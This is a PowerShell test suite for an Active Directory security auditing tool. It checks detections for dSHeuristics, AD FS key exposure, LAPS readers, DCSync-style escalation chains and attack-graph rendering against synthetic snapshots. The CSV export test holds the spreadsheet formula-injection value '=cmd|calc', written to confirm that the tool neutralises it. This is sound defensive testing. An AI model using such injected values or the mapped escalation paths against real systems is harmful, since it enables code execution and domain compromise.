Assert-True (@($rDs.Findings | Where-Object { $_.Type -like 'dsheuristics_*' -or $_.Type -eq 'anonymous_ldap_enabled' }).Count -eq 0) 'a hardened dSHeuristics string produces no finding at all'
# An unset attribute is the default behavior, so only the CVE-2021-42291 pair fires.
$snapDs.domain.dsHeuristics = $null
$rDs0 = Invoke-Analysis $snapDs
Assert-True (@($rDs0.Findings | Where-Object { $_.Type -like 'dsheuristics_*' }).Count -eq 1 -and (Has $rDs0 'dsheuristics_ldap_add_unprotected' 'moosebank.local')) 'no dSHeuristics at all: only the CVE-2021-42291 default is reported'
Assert-True (@($rDs0.Findings | Where-Object { $_.Type -eq 'dsheuristics_ldap_add_unprotected' })[0].Detail -match 'not set') 'the finding says the attribute is not set'
$snapDs2 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapDs2.meta.collectionErrors = @([PSCustomObject]@{ section = 'domain.dsHeuristics'; message = 'Access is denied (synthetic)' })
$rDs2 = Invoke-Analysis $snapDs2
Assert-True (@($rDs2.Findings | Where-Object { $_.Type -like 'dsheuristics_*' }).Count -eq 0 -and (@($rDs2.NotEvaluated | ForEach-Object { $_.Type }) -contains 'dsheuristics_spn_uniqueness_off')) 'a failed dSHeuristics read is not evaluated and silent'
# Reanimate-Tombstones, DPAPI backup key, AdminSDHolder inheritance, OU deletion protection.
Assert-True (Has $r 'reanimate_tombstones_right' 'MOOSEBANK\Helpdesk' 'Medium') 'Reanimate-Tombstones granted to a non-Tier 0 principal flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'reanimate_tombstones_right' }).Count -eq 1) 'the default holders of Reanimate-Tombstones are not flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'dangerous_ace_tier0' -and $_.Detail -match 'Reanimate' }).Count -eq 0) 'Reanimate-Tombstones is not also reported as a generic dangerous ACE'
Assert-True (Has $r 'dpapi_backup_key_readable' 'MOOSEBANK\Helpdesk' 'High') 'non-Tier 0 read on the DPAPI domain backup key flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'dpapi_backup_key_readable' }).Count -eq 1) 'SYSTEM on the DPAPI backup key is expected'
$snapDp = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapDp.acls = @($snapDp.acls | Where-Object { $_.target -ne 'DpapiBackupKey' })
$rDp = Invoke-Analysis $snapDp
Assert-True (@($rDp.Findings | Where-Object { $_.Type -eq 'dpapi_backup_key_readable' }).Count -eq 0 -and (@($rDp.NotEvaluated | ForEach-Object { $_.Type }) -contains 'dpapi_backup_key_readable')) 'older snapshot without the DPAPI backup key: not evaluated and silent'
Assert-True (Has $r 'adminsdholder_inheritance_enabled' 'AdminSDHolder' 'High') 'AdminSDHolder with inheritance on flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'adminsdholder_inheritance_enabled' })[0].Detail -match 'Helpdesk') 'the AdminSDHolder finding names the entries that already arrived by inheritance'
$snapAs = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapAs.acls | Where-Object { $_.target -eq 'AdminSDHolder' })[0].inheritanceProtected = $true
Assert-True (-not (Has (Invoke-Analysis $snapAs) 'adminsdholder_inheritance_enabled' 'AdminSDHolder')) 'AdminSDHolder with inheritance blocked is clean'
$snapAs2 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($a in @($snapAs2.acls)) { $a.PSObject.Properties.Remove('inheritanceProtected') }
$rAs2 = Invoke-Analysis $snapAs2
Assert-True (@($rAs2.Findings | Where-Object { $_.Type -eq 'adminsdholder_inheritance_enabled' }).Count -eq 0 -and (@($rAs2.NotEvaluated | ForEach-Object { $_.Type }) -contains 'adminsdholder_inheritance_enabled')) 'older snapshot without the inheritance flag: not evaluated and silent'
Assert-True (Has $r 'ou_not_protected_from_deletion' 'OU=ServiceAccounts,OU=MooseBank,DC=moosebank,DC=local' 'Low') 'populated OU without deletion protection flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'ou_not_protected_from_deletion' }).Count -eq 1) 'an empty unprotected OU is not reported'
$snapOu = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($o in @($snapOu.ouAcls)) { $o.PSObject.Properties.Remove('protectedFromDeletion') }
$rOu = Invoke-Analysis $snapOu
Assert-True (@($rOu.Findings | Where-Object { $_.Type -eq 'ou_not_protected_from_deletion' }).Count -eq 0 -and (@($rOu.NotEvaluated | ForEach-Object { $_.Type }) -contains 'ou_not_protected_from_deletion')) 'older snapshot without the protection flag: not evaluated and silent'
# AD FS / Golden SAML.
Assert-True (Has $r 'adfs_dkm_key_readable' 'NT AUTHORITY\Authenticated Users' 'Critical') 'any account able to read the AD FS DKM key = Critical'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'adfs_dkm_key_readable' }).Count -eq 1) 'the AD FS service account reading its own DKM key is expected, not a finding'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'adfs_dkm_key_readable' })[0].Detail -match 'key object') 'the DKM finding says which object is readable'
Assert-True (Has $r 'adfs_service_account_not_gmsa' 'svc_adfs' 'Medium') 'AD FS running as a plain user account flagged'
Assert-True (Has $r 'adfs_service_account_password_old' 'svc_adfs' 'Medium') 'AD FS service account password not rotated flagged'
$snapFs = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapFs.adfs = [PSCustomObject]@{ present = $false; farms = @() }
$rFs = Invoke-Analysis $snapFs
Assert-True (@($rFs.Findings | Where-Object { $_.Type -like 'adfs_*' }).Count -eq 0 -and -not (@($rFs.NotEvaluated | ForEach-Object { $_.Type }) -contains 'adfs_dkm_key_readable')) 'no AD FS in the domain is a clean result, not a gap'
$snapFs2 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapFs2.PSObject.Properties.Remove('adfs')
$rFs2 = Invoke-Analysis $snapFs2
Assert-True (@($rFs2.Findings | Where-Object { $_.Type -like 'adfs_*' }).Count -eq 0 -and (@($rFs2.NotEvaluated | ForEach-Object { $_.Type }) -contains 'adfs_dkm_key_readable')) 'older snapshot without the AD FS container: not evaluated and silent'
$snapFs3 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$gmsaSid = @($snapFs3.serviceAccounts | Where-Object { $_.samAccountName -eq 'gmsa_sql$' })[0].sid
$svcSid = @($snapFs3.users | Where-Object { $_.samAccountName -eq 'svc_adfs' })[0].sid
foreach ($rec in @(@($snapFs3.adfs.farms[0].acl) + @($snapFs3.adfs.farms[0].keyAcls))) {
    foreach ($ace in @($rec.aces)) { if ($ace.sid -eq $svcSid) { $ace.sid = $gmsaSid; $ace.name = 'MOOSEBANK\gmsa_sql$' } }
}
$rFs3 = Invoke-Analysis $snapFs3
Assert-True (@($rFs3.Findings | Where-Object { $_.Type -eq 'adfs_service_account_not_gmsa' -or $_.Type -eq 'adfs_service_account_password_old' }).Count -eq 0 -and (Has $rFs3 'adfs_dkm_key_readable' 'NT AUTHORITY\Authenticated Users')) 'an AD FS farm on a gMSA leaves both service-account checks clean'
# NetSessionEnum (NetCease).
Assert-True (Has $r 'net_session_enum_open' 'dc01.moosebank.local' 'Medium') 'session enumeration open to Authenticated Users flagged'
Assert-True (-not (Has $r 'net_session_enum_open' 'dc02.moosebank.local')) 'a DC with NetCease applied is clean'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'net_session_enum_open' })[0].Detail -match 'Authenticated Users') 'the finding names the principal that may enumerate'
$snapNs = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapNs.health.dcState | Where-Object { $_.dc -eq 'dc01.moosebank.local' })[0].netSessionAces = @()
Assert-True (@((Invoke-Analysis $snapNs).Findings | Where-Object { $_.Type -eq 'net_session_enum_open' -and $_.Object -eq 'dc01.moosebank.local' })[0].Detail -match 'not set') 'an unset SrvsvcSessionInfo is the permissive default, not a clean result'
$snapNs2 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($s in @($snapNs2.health.dcState)) { $s.PSObject.Properties.Remove('netSessionAces') }
$rNs2 = Invoke-Analysis $snapNs2
Assert-True (@($rNs2.Findings | Where-Object { $_.Type -eq 'net_session_enum_open' }).Count -eq 0 -and (@($rNs2.NotEvaluated | ForEach-Object { $_.Type }) -contains 'net_session_enum_open')) 'older snapshot without the session permissions: not evaluated and silent'
$snapNs3 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapNs3.health.dcState | Where-Object { $_.dc -eq 'dc01.moosebank.local' })[0].netSessionAces = $null
$rNs3 = Invoke-Analysis $snapNs3
Assert-True (-not (Has $rNs3 'net_session_enum_open' 'dc01.moosebank.local') -and @($rNs3.NotEvaluated | Where-Object { $_.Type -eq 'net_session_enum_open' -and $_.Reason -match 'remote registry rights' }).Count -eq 1) 'a failed registry read on one DC is reported as a gap naming that DC'
# ------------------------------------------------------------------ deep
Write-Host "[deep]"
& (Join-Path $PSScriptRoot 'New-SyntheticSnapshot.ps1') -Scenario demo -Deep -OutFile (Join-Path $tmp 'deep.json') | Out-Null
$deep = Import-ADSnapshot (Join-Path $tmp 'deep.json')
$rd = Invoke-Analysis $deep
Assert-True (@($rd.NotEvaluated | Where-Object { $_.Type -eq 'dangerous_ace_anywhere' }).Count -eq 0) 'deep run evaluates dangerous_ace_anywhere'
Assert-True (Has $rd 'dangerous_ace_anywhere' 'MOOSEBANK\Helpdesk' 'High') 'deep: non-priv GenericAll over a DA'
Assert-True ($rd.Findings.Count -eq 257) "deep total findings: expected 257, got $($rd.Findings.Count)"
Assert-True (Has $rd 'kds_root_key_readable' 'MOOSEBANK\Helpdesk' 'High') 'deep: Helpdesk can read the KDS root key (Golden gMSA)'
Assert-True (-not (Has $rd 'kds_root_key_readable' 'MOOSEBANK\Domain Admins')) 'deep: Domain Admins on the KDS root key is the default'
Assert-True (@($r.NotEvaluated | Where-Object { $_.Type -eq 'kds_root_key_readable' }).Count -eq 1) 'kds_root_key_readable not evaluated without -Deep'
$deepOld = Import-ADSnapshot (Join-Path $tmp 'deep.json')
$deepOld.PSObject.Properties.Remove('kdsRootKeyAcls')
$rdOld = Invoke-Analysis $deepOld
Assert-True (-not (Has $rdOld 'kds_root_key_readable' 'MOOSEBANK\Helpdesk') -and @($rdOld.NotEvaluated | Where-Object { $_.Type -eq 'kds_root_key_readable' }).Count -eq 1) 'kds_root_key_readable not evaluated on an older -Deep snapshot'
Assert-True (Has $rd 'dangerous_ace_anywhere' 'NT AUTHORITY\Authenticated Users' 'Critical') 'deep: Authenticated Users WriteDacl on OU (Critical)'
Assert-True ((Has $rd 'dangerous_ace_anywhere' 'MOOSEBANK\IT-Ops' 'High') -and @($rd.Findings | Where-Object { $_.Type -eq 'dangerous_ace_anywhere' -and $_.Object -eq 'MOOSEBANK\IT-Ops' })[0].Detail -match 'User-Account-Restrictions') 'deep: WriteAccountRestrictions (RBCD) over a server flagged'
# The lab chain of tests\lab (what New-LabAttackPaths.ps1 plants) built into a deep snapshot, then read by Test-LabAttackMap.ps1.
$labDom = 'S-1-5-21-1111111111-2222222222-3333333333'; $labDn = 'DC=moosebank,DC=local'
$labJson = Get-Content -Raw (Join-Path $tmp 'deep.json') | ConvertFrom-Json
$mkG = { param($n, $rid) [PSCustomObject]@{ name = $n; samAccountName = $n; distinguishedName = "CN=$n,OU=IDWolfLab,$labDn"; sid = "$labDom-$rid"; groupScope = 'Global'; groupCategory = 'Security'; adminCount = $null; members = @() } }
$lh = & $mkG 'LabHelpdesk' 9101; $lo = & $mkG 'LabOps' 9102; $ls = & $mkG 'LabAdminsShadow' 9103
$labSvc = [PSCustomObject]@{ kind = 'user'; samAccountName = 'lab.svcsync'; distinguishedName = "CN=lab.svcsync,OU=IDWolfLab,$labDn"; sid = "$labDom-9104"; enabled = $true; userAccountControl = 512
    pwdLastSet = '2026-09-20T08:00:00.0000000Z'; lastLogonTimestamp = $null; whenCreated = '2026-09-20T08:00:00.0000000Z'; servicePrincipalNames = @(); adminCount = $null; primaryGroupId = 513
    description = ''; descriptionSuspicious = $false; sidHistory = @(); supportedEncryptionTypes = $null; allowedToDelegateTo = @(); rbcdPrincipals = @(); keyCredentialCount = 0; hasUnixPassword = $false }
$labJson.groups = @($labJson.groups) + @($lh, $lo, $ls)
$labJson.users = @($labJson.users) + @($labSvc)
$mkAce = { param($sid, $name, $rights, $ot) [PSCustomObject]@{ sid = $sid; name = $name; rights = $rights; accessType = 'Allow'; objectType = $ot; inheritedObjectType = '00000000-0000-0000-0000-000000000000'; inheritanceType = 'None'; isInherited = $false } }
$zeroGuid = '00000000-0000-0000-0000-000000000000'
$mkAcl = { param($victim, $class, $ace) [PSCustomObject]@{ target = "obj:$($victim.distinguishedName)"; distinguishedName = $victim.distinguishedName; objectClass = $class; ownerSid = "$labDom-512"; ownerName = 'MOOSEBANK\Domain Admins'; aces = @($ace) } }
$labJson.deepAcls = @($labJson.deepAcls) + @(
    (& $mkAcl $lo 'group' (& $mkAce $lh.sid 'MOOSEBANK\LabHelpdesk' 'GenericWrite' $zeroGuid))
    (& $mkAcl $ls 'group' (& $mkAce $lo.sid 'MOOSEBANK\LabOps' 'WriteDacl' $zeroGuid))
    (& $mkAcl $labSvc 'user' (& $mkAce $ls.sid 'MOOSEBANK\LabAdminsShadow' 'GenericAll' $zeroGuid)))
$rootAcl = @($labJson.acls | Where-Object { $_.target -eq 'DomainRoot' })[0]
$rootAcl.aces = @($rootAcl.aces) + @((& $mkAce $labSvc.sid 'MOOSEBANK\lab.svcsync' 'ExtendedRight' '1131f6ad-9c07-11d1-f79f-00c04fc2dcd2'))
$labFile = Join-Path $tmp 'lab_chain.json'
[System.IO.File]::WriteAllText($labFile, ($labJson | ConvertTo-Json -Depth 20), (New-Object System.Text.UTF8Encoding($false)))
$hostExe = (Get-Process -Id $PID).Path
$labOut = & $hostExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $PSScriptRoot 'lab\Test-LabAttackMap.ps1') -Snapshot $labFile -OutHtml (Join-Path $tmp 'lab_map.html') 2>&1 | Out-String
Assert-True ($LASTEXITCODE -eq 0 -and $labOut -match 'chain test passed') "Test-LabAttackMap passes on a snapshot with the 4-step chain (exit $LASTEXITCODE)"
$labHtmlText = Get-Content -Raw (Join-Path $tmp 'lab_map.html')
Assert-True (([regex]::Matches($labHtmlText, "data-to='")).Count -ge 3) 'the lab chain map draws at least 3 hop arrows'
# LAPS readers surface only with the deep ACL sweep.
Assert-True (@($rd.NotEvaluated | Where-Object { $_.Type -eq 'laps_readers' }).Count -eq 0) 'deep run evaluates laps_readers'
Assert-True (Has $rd 'laps_readers' 'MOOSEBANK\Helpdesk' 'High') 'deep: non-Tier 0 principal can read a LAPS password'
Assert-True (@($rd.Findings | Where-Object { $_.Type -eq 'laps_readers' })[0].Detail -match '1 computer') 'laps_readers names the computer count'
Assert-True (@($rd.Findings | Where-Object { $_.Type -eq 'laps_readers' }).Count -eq 1) 'laps_readers: Tier 0-only reader (Domain Admins) not flagged'
Assert-True (@($r.NotEvaluated | Where-Object { $_.Type -eq 'laps_readers' }).Count -eq 1) 'non-deep run marks laps_readers not evaluated'
Assert-True (-not (Has $rd 'dangerous_ace_anywhere' 'MOOSEBANK\Domain Admins')) 'deep: privileged principal ACE not flagged'
$cleanUserAces = @($rd.Findings | Where-Object { $_.Type -eq 'dangerous_ace_anywhere' -and $_.Detail -match "user001" })
Assert-True ($cleanUserAces.Count -eq 0) 'deep: object with only default ACEs produces no finding'
Assert-True (@($r.NotEvaluated | Where-Object { $_.Type -eq 'dangerous_ace_anywhere' }).Count -eq 1) 'non-deep run marks dangerous_ace_anywhere not evaluated'

# --------------------------------------------------------------- partial
Write-Host "[partial]"
$partial = Import-ADSnapshot (Join-Path $tmp 'partial.json')
$rp = Invoke-Analysis $partial
$ne = @($rp.NotEvaluated | ForEach-Object { $_.Type })
Assert-True ($rp.Findings.Count -eq 236) "partial total findings: expected 236, got $($rp.Findings.Count)"
Assert-True (($ne -join ',') -eq 'fgpp_weak,dcsync_rights,sync_laps_rights,dangerous_ace_tier0,nonstandard_owner_tier0,reanimate_tombstones_right,dpapi_backup_key_readable,adminsdholder_inheritance_enabled,gpp_cpassword,sysvol_writable,sysvol_script_secrets,dangerous_ace_anywhere,kds_root_key_readable,badsuccessor_dmsa_create,laps_readers,gpo_autologon_password,gpo_trusted_root_added,bitlocker_key_missing,pwq_duplicate_passwords,pwq_default_password,pwq_empty_password,pwq_breached_password,pwq_cleartext_stored') "partial not-evaluated set: got $($ne -join ',')"

# ------------------------------------------------------------- mutations
Write-Host "[mutations]"
$m = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$m.domain.passwordPolicy.complexityEnabled = $false
$m.domain.passwordPolicy.reversibleEncryptionEnabled = $true
$m.domain.passwordPolicy.minPasswordAgeDays = 0
$m.domain.passwordPolicy.passwordHistoryCount = 12
$m.domain.authPolicySiloCount = 2
$m.domain.lapsV2Schema = $false
$m.domain.domainMode = 'Windows2016Domain'
($m.users | Where-Object samAccountName -eq 'Guest').enabled = $true
$m.domainControllers = @($m.domainControllers | Where-Object { $_.name -ne 'DC02' })
$rm = Invoke-Analysis $m
Assert-True (Has $rm 'password_policy_no_complexity' 'Default Domain Policy') 'complexity disabled'
Assert-True (Has $rm 'reversible_encryption_policy' 'Default Domain Policy' 'Critical') 'reversible encryption policy'
Assert-True (Has $rm 'password_policy_min_age_zero' 'Default Domain Policy') 'min password age 0 detected'
Assert-True (Has $rm 'password_policy_history_weak' 'Default Domain Policy') 'short password history detected'
Assert-True (-not (Has $rm 'auth_policy_silo_unused' 'moosebank.local')) 'auth policy silos present -> no non-adoption finding'
Assert-True (Has $rm 'laps_not_deployed' 'moosebank.local') 'LAPS schema absent'
Assert-True (-not @($rm.Findings | Where-Object Type -eq 'laps_missing').Count) 'no per-computer LAPS findings when LAPS absent'
Assert-True (-not @($rm.Findings | Where-Object Type -eq 'functional_level_outdated').Count) '2016 functional level accepted'
Assert-True (Has $rm 'guest_enabled' 'Guest') 'Guest enabled'
Assert-True (Has $rm 'single_dc' 'DC01') 'single writable DC (RODC not counted)'

# ----------------------------------------------- exceptions and comparison
Write-Host "[exceptions / compare]"
$script:RefDate = ConvertTo-UtcDate $demo.meta.collectedAtUtc
$exc = @(
    [PSCustomObject]@{ type = 'kerberoastable_user'; object = 'svc_web'; reason = 'test'; owner = 'qa'; expires = '2027-01-01' }
    [PSCustomObject]@{ type = 'trust_no_selective_auth'; object = '*'; reason = 'test'; owner = 'qa'; expires = '' }
    [PSCustomObject]@{ type = 'inactive_user'; object = 'mario.rossi.old'; reason = 'expired'; owner = 'qa'; expires = '2026-01-01' }
)
$split = Split-FindingsByException -Findings $r.Findings -Exceptions $exc
Assert-True (@($split.Accepted).Count -eq 3) "accepted: expected 3, got $(@($split.Accepted).Count)"
Assert-True (@($split.Expired).Count -eq 1) 'expired exception detected'
Assert-True (@($split.Active | Where-Object { $_.Type -eq 'inactive_user' }).Count -eq 1) 'expired exception does not hide the finding'

$csv = Join-Path $tmp 'prev.csv'
Export-FindingsCsv -Findings $r.Findings -Path $csv
$cmp = Get-FindingsComparison -Findings $rm.Findings -PreviousCsv $csv
Assert-True (@($cmp.New | Where-Object Type -eq 'guest_enabled').Count -eq 1) 'comparison: new finding detected'
Assert-True (@($cmp.Resolved | Where-Object Type -eq 'dc_obsolete_os').Count -eq 1) 'comparison: resolved finding detected'

# A value taken from the directory must not reach a spreadsheet as a formula, and neutralising it
# must not make the same finding look new on the next run.
$fx = @([PSCustomObject]@{ Severity = 'High'; Type = 'kerberoastable_user'; Title = 'T'; Category = 'Kerberos'; Object = '=cmd|calc'; ObjectType = 'user'; ObjectDn = '-CN=x,DC=y'; Detail = '@SUM(1)'; Mitre = 'T1558.003' })
$fxCsv = Join-Path $tmp 'formula.csv'
Export-FindingsCsv -Findings $fx -Path $fxCsv
$fxText = Get-Content -LiteralPath $fxCsv -Raw
Assert-True ($fxText -match '"''=cmd\|calc"' -and $fxText -match '"''-CN=x,DC=y"' -and $fxText -match '"''@SUM\(1\)"') "CSV: a cell starting with = - @ is neutralised with an apostrophe (got $(($fxText -split "`r`n")[1]))"
$fxRead = @(Import-Csv -LiteralPath $fxCsv)
Assert-True ((($fxRead[0].PSObject.Properties.Name) -join ',') -eq 'Severity,Type,Title,Category,Object,ObjectType,ObjectDn,Detail,Mitre,Controls,Benchmarks') 'CSV: the columns and their order are unchanged'
$fxCmp = Get-FindingsComparison -Findings $fx -PreviousCsv $fxCsv
Assert-True (@($fxCmp.New).Count -eq 0 -and @($fxCmp.Resolved).Count -eq 0 -and @($fxCmp.Persisting).Count -eq 1) 'CSV: a neutralised cell still matches the same finding on the next run'
$fxGone = Get-FindingsComparison -Findings @() -PreviousCsv $fxCsv
Assert-True (@($fxGone.Resolved).Count -eq 1 -and "$($fxGone.Resolved[0].Object)" -eq '=cmd|calc' -and "$($fxGone.Resolved[0].Detail)" -eq '@SUM(1)') 'CSV: the resolved list shows the original value, without the apostrophe'

# HTML renders
$score = Get-HygieneScore -Findings $split.Active
$html = ConvertTo-ReportHtml -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Split $split -Score $score -NotEvaluated @() -Comparison $cmp -Config $config -ToolVersion 'test' -ElapsedText '0s'
Assert-True ($html -match '</html>\s*$' -and $html -match 'Accepted risks') 'HTML report renders with all sections'
Assert-True ($html -match 'Attack-path map' -and $html -match "class='attack-map'") 'HTML report includes the attack-path map'
Assert-True ($html -match 'Collection and connection' -and $html -match 'from PAW-01 via dc01\.moosebank\.local' -and $html -match 'over ADWS \(TCP 9389\), first answer in 412 ms' -and $html -match 'answered by dc01\.moosebank\.local, site Milano-HQ' -and $html -match '<td>5985</td><td>WinRM</td><td><span class="no">closed</span>') 'HTML report shows the DC used, the connection timings and the ports'
$oldMeta = [PSCustomObject]@{ collectedFrom = 'PAW-01'; collectedBy = 'X\y'; server = 'dc01.moosebank.local' }
Assert-True ((ConvertTo-ConnectionHtml -Meta $oldMeta) -match 'older collector: only the server name' ) 'a snapshot without meta.connection says so instead of showing empty diagnostics'
$ldapsMeta = $demo.meta | ConvertTo-Json -Depth 10 | ConvertFrom-Json
$ldapsMeta.connection.diagnostics.ldap.protocol = 'LDAPS'
Assert-True ((ConvertTo-ConnectionHtml -Meta $ldapsMeta) -match 'over LDAPS \(TCP 636: 389 did not answer\), answered by dc01' -and $html -notmatch 'over LDAPS') 'report: a bind made over LDAPS says so, a plain LDAP bind does not'
# Attack graph model
$graph = Get-AttackGraph -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings $r.Findings
Assert-True (@($graph.Nodes).Count -gt 0) 'attack graph has escalation source nodes'
Assert-True (@($graph.Edges | Where-Object { $_.Kind -eq 'DCSync' }).Count -ge 1) 'attack graph has a DCSync edge'
# Multi-hop: A has a right over B, B has a right over C, C has DCSync. A must sit two hops from Tier 0.
$hopA = $r.Index.Users | Where-Object samAccountName -eq 'adm.rossi' | Select-Object -First 1
$hopB = $r.Index.Users | Where-Object samAccountName -eq 'adm.bianchi' | Select-Object -First 1
$hopC = $r.Index.Users | Where-Object samAccountName -eq 'loop.user' | Select-Object -First 1
$hopFindings = @(
    [PSCustomObject]@{ Type = 'dcsync_rights'; Object = "MOOSEBANK\$($hopC.samAccountName)"; ObjectType = 'acl'; ObjectDn = ''; Severity = 'Critical'; Detail = 'DCSync.' }
    [PSCustomObject]@{ Type = 'dangerous_ace_anywhere'; Object = "MOOSEBANK\$($hopB.samAccountName)"; ObjectType = 'acl'; ObjectDn = $hopC.distinguishedName; Severity = 'High'; Detail = "GenericWrite over user '$($hopC.samAccountName)'." }
    [PSCustomObject]@{ Type = 'dangerous_ace_anywhere'; Object = "MOOSEBANK\$($hopA.samAccountName)"; ObjectType = 'acl'; ObjectDn = $hopB.distinguishedName; Severity = 'High'; Detail = "WriteDacl over user '$($hopB.samAccountName)'." }
)
$hopGraph = Get-AttackGraph -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings $hopFindings
$lvl = @{}; foreach ($n in $hopGraph.Nodes) { $lvl[($n.Label -split '\\')[-1]] = $n.Level }
Assert-True ($lvl['adm.rossi'] -eq 2 -and $lvl['adm.bianchi'] -eq 1 -and $lvl['loop.user'] -eq 0) "attack graph: hop levels A=2, B=1, C=0 (got $($lvl['adm.rossi'])/$($lvl['adm.bianchi'])/$($lvl['loop.user']))"
Assert-True (@($hopGraph.Edges | Where-Object { $_.To -ge 0 }).Count -eq 2) 'attack graph: two edges are hops between boxes, not jumps to Tier 0'
$hopHtml = ConvertTo-AttackMapHtml -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings $hopFindings
Assert-True (([regex]::Matches($hopHtml, "data-to='")).Count -eq 2 -and $hopHtml -match 'hops of one chain') 'attack map HTML draws the hops and explains them'
# A right over an object that is neither a source nor Tier 0 is drawn dashed (unverified); a hop and a right over Tier 0 are not.
$plainUser = $r.Index.Users | Where-Object { $_.kind -eq 'user' -and -not (Test-IsPrivileged $r.PrivMap $_) } | Select-Object -First 1
$unvFindings = @([PSCustomObject]@{ Type = 'dangerous_ace_anywhere'; Object = 'MOOSEBANK\someone'; ObjectType = 'acl'; ObjectDn = $plainUser.distinguishedName; Severity = 'High'; Detail = "GenericAll over user '$($plainUser.samAccountName)'." })
$unvGraph = Get-AttackGraph -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings $unvFindings
Assert-True (@($unvGraph.Edges | Where-Object { $_.Unverified }).Count -eq 1) 'attack graph: ACL over a non-Tier 0, non-source object is unverified'
Assert-True (@($hopGraph.Edges | Where-Object { $_.Unverified }).Count -eq 0) 'attack graph: hops are not marked unverified'
$t0Obj = @($r.PrivMap.Groups.Values | Select-Object -First 1)[0].Group
$t0Graph = Get-AttackGraph -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings @([PSCustomObject]@{ Type = 'dangerous_ace_anywhere'; Object = 'MOOSEBANK\someone'; ObjectType = 'acl'; ObjectDn = $t0Obj.distinguishedName; Severity = 'High'; Detail = "GenericAll over group 'x'." })
Assert-True (@($t0Graph.Edges | Where-Object { $_.Unverified }).Count -eq 0) 'attack graph: ACL over a Tier 0 group is not unverified'
Assert-True ((ConvertTo-AttackMapHtml -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings $unvFindings) -match "stroke-dasharray='5,4'") 'attack map draws an unverified arrow dashed'
# Flat findings keep the old layout (no chain note, no hop arrows).
$flatHtml = ConvertTo-AttackMapHtml -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Findings @($hopFindings[0])
Assert-True ($flatHtml -notmatch "data-to='" -and $flatHtml -notmatch 'hops of one chain') 'attack map without chains keeps the flat layout'
Assert-True (@($graph.Trusts).Count -ge 1) 'attack graph includes external/forest trusts'
# Kinds added to the map, and the conditional ones.
$gById = @{}; foreach ($n in $graph.Nodes) { $gById[$n.Id] = $n }
function GEdge { param($G, [string]$From, [string]$To, [string]$Kind)
    $ids = @{}; foreach ($n in $G.Nodes) { $ids[$n.Id] = $n.Label }
    , @($G.Edges | Where-Object { $ids[$_.From] -eq $From -and ($(if ($To -eq 'T0') { $_.To -lt 0 } else { $ids[$_.To] -eq $To })) -and $_.Kind -like $Kind }) }
Assert-True ((GEdge $graph 'MOOSEBANK-CA' 'T0' 'AD CS ESC8*').Count -eq 1 -and (GEdge $graph 'partner.example' 'T0' 'Trust without SID filtering').Count -eq 1 -and (GEdge $graph 'svc_backup' 'T0' 'Operator group*').Count -eq 1 -and (GEdge $graph 'RODC01' 'T0' 'Tier 0 password cached on RODC').Count -eq 1) 'attack graph: AD CS on the CA, SID filtering, operator groups and RODC caches are on the map'
Assert-True ((GEdge $graph 'evil.user' 'T0' 'Privileged SID history').Count -eq 1 -and -not @($graph.Nodes | Where-Object { $_.Label -eq 'migrated.user' }).Count) 'attack graph: privileged SID history is a path, a foreign SID history is not'
Assert-True (@((GEdge $graph 'GPO {31B2F340-016D-11D2-945F-00C04FB984F9}' 'T0' 'GPP password*') | Where-Object { $_.Unverified }).Count -eq 1 -and @((GEdge $graph 'MooseBank DC Extra: \\fs01.moosebank.local\it$\dc-tools.cmd' 'T0' 'GPO runs code*') | Where-Object { -not $_.Unverified }).Count -eq 1 -and @((GEdge $graph 'Workstation Baseline: \\fs01\inventory\agent.exe' 'T0' 'GPO runs code*') | Where-Object { $_.Unverified }).Count -eq 1) 'attack graph: GPP passwords and workstation GPO scripts are dashed, a DC GPO script is not'
# Entry point: what any domain account can start from.
$anyNode = @($graph.Nodes | Where-Object { $_.Label -eq 'Any domain user' })
Assert-True ($anyNode.Count -eq 1 -and $anyNode[0].Type -eq 'entry' -and $anyNode[0].Level -ge 1) 'attack graph: one "Any domain user" entry box, at the left of a chain'
Assert-True ((GEdge $graph 'Any domain user' 'svc_sql_admin' 'Kerberoast').Count -eq 1 -and (GEdge $graph 'Any domain user' 'Moose ESC1 Vulnerable' 'Enroll').Count -eq 1 -and (GEdge $graph 'Any domain user' 'MOOSEBANK-CA' 'Coerce a DC, relay').Count -eq 1 -and (GEdge $graph 'Any domain user' 'T0' 'noPac (dc02.moosebank.local)').Count -eq 1) 'attack graph: any user can Kerberoast, enroll ESC1, relay to the CA and use noPac (quota > 0)'
Assert-True (-not (GEdge $graph 'Any domain user' 'Moose User' '*').Count) 'attack graph: a template only admins can enroll is not an entry'
# Membership: the non-Tier 0 members of a source group are one hop behind it.
Assert-True ((GEdge $graph 'hd.operator1' 'MOOSEBANK\Helpdesk' 'Member of Helpdesk').Count -eq 1 -and -not (GEdge $graph 'helpdesk.lead' 'MOOSEBANK\Helpdesk' 'Member of*').Count) 'attack graph: Helpdesk members are hops; the Tier 0 member is not drawn as a source'
# An ACL over a host with unconstrained delegation is a hop to that host.
